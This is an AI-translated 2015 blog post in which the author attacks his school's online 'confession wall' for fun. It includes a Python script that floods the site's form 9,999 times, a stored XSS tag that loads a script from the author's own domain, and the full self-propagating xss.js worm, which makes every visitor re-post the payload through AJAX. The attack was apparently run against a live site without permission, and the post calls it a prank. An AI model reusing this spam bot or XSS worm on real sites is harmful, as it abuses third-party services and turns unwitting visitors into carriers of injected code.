---
ref: 2015-02-06-express-love-by-XSS
lang: en
translation_type: ai
translation_model: "Gemini"
translation_date: 2026-11-22
title: "Using XSS to Make Everyone Confess Love for Me"
subtitle: "Ramblings of a single dog (a purely technical test with no crush involved)"
---

Lately I've been finding my school's confession wall pretty fun, and it's quite popular too. It has fun features like a confession leaderboard, so you constantly see people spamming messages and boosting rankings.

Valentine's Day is coming up on the 14th, so right now is definitely peak confession season—obviously I had to join in on the fun.

Just posting a confession by myself is kinda boring, though. For instance, seeing how janky the system was, I wrote a Python script to spam it nonstop—9,999 times, right? (I've redacted the form action URL in the code below =。=)

    def tryPost( receiver, sender, msg):
        postData = 'save=1&book_title='+urllib.quote(receiver)+'&book_name='
                +urllib.quote(sender)+'&book_body='+urllib.quote(msg)
                +'&submit=%E5%8F%91%E5%B8%83';
        #print(postData);
        req = urllib2.Request(BaseURL,postData);
        req.add_header('Referer', BaseURL);
        urllib2.urlopen(req);
        return;

    for i in range(0,9999):
        tryPost('P^2','Anonymous','You know who.');

Here's the result—straight up spammed 9,999 times.

<center><a href="{{ site.baseurl }}/imgs/201502/01-9999-loves.jpeg" target="_blank"><img src="{{ site.baseurl }}/imgs/201502/01-9999-loves.jpeg" style="max-width:100%;"/></a></center>

If you look closely at the code, you'll notice the form actually submits a `submit` element along with it—how painstakingly "thoughtful" (read: diabolical) of them! That ended up making the XSS part harder later on!

----

Now for the XSS. Like I said earlier, this confession wall is super janky—no CAPTCHA, no XSS filtering. I can inject arbitrary HTML right into it.

My goal now is to make every single person who visits the page submit a confession to my target on my behalf!

**Technical challenges:**

1. Injecting the XSS payload;
2. Keeping the XSS payload under 200 characters (testing showed the database varchar column is limited to 200 bytes, and HTML POST URL-encodes Chinese characters into "%XX%XX%XX");
3. Since the script may get loaded multiple times on a single page, we need to ensure it only takes effect once—otherwise it'll spam endlessly, which is way too shameless;
4. Ignoring the POST response, otherwise it returns an alert snippet that ruins the user experience;
5. Using jQuery to insert a confession image at the top of the page—doing this in vanilla JS is a pain since appendChild only appends to the end by default;
6. Because there's an element named submit, calling form.submit() fails with an "object is not a method" error.

----

**The submitted XSS payload:**

    <script type="text/javascript" src="http://mewx.org/js/xss.js"></script>

I've already trimmed this snippet down as short as possible. I originally planned to include an image tag right in front of it, but that went over the length limit, so I moved the image injection into xss.js instead.

P.S. Just pushed this post and realized my own blog page got hit with that script \_(:3」∠)\_ Welp. Missed a question mark during my final check..

**XSS.JS:**

    // 省略 jQuery 代码
    $(document).ready(function(){
        var obj = document.getElementById("LoveX");
        if(obj) return;

        $("body:first").prepend("<img id=\"LoveX\" src=\"http://www.dwz.cn/XXXXX\" style=\"width:350px;height:350px\"/>");
        //$(".LoveX").insertAfter("header");

        // Ajax
        var params = {save:1,book_title:'此处打码',book_name:'MewX',book_body:'<script type=\"text/javascript\" src=\"http://mewx.org/js/xss.js\"></script>',submit:'发布'};
        url = 'http://xxxxxxxxx.sinaapp.com/add_express.php';
        $.post(url,params,function(data){
            // ignore data
        });
    })

Final result: as shown below, everyone who visits the page ends up submitting a confession for me!~~

<center><a href="{{ site.baseurl }}/imgs/201502/02-XSS-express-love.jpeg" target="_blank"><img src="{{ site.baseurl }}/imgs/201502/02-XSS-express-love.jpeg" style="max-width:100%;"/></a></center>

Wonder how much traffic it'll get by February 14th? Haha, I just saw someone's script duking it out with mine in a spam battle!!!

----

Addendum: All of the above is purely a prank—the target of the confession has nothing to do with me whatsoever \_(:з」∠)\_ I just hope this helps everyone learn a bit about XSS. These malicious antics are strictly for technical research.
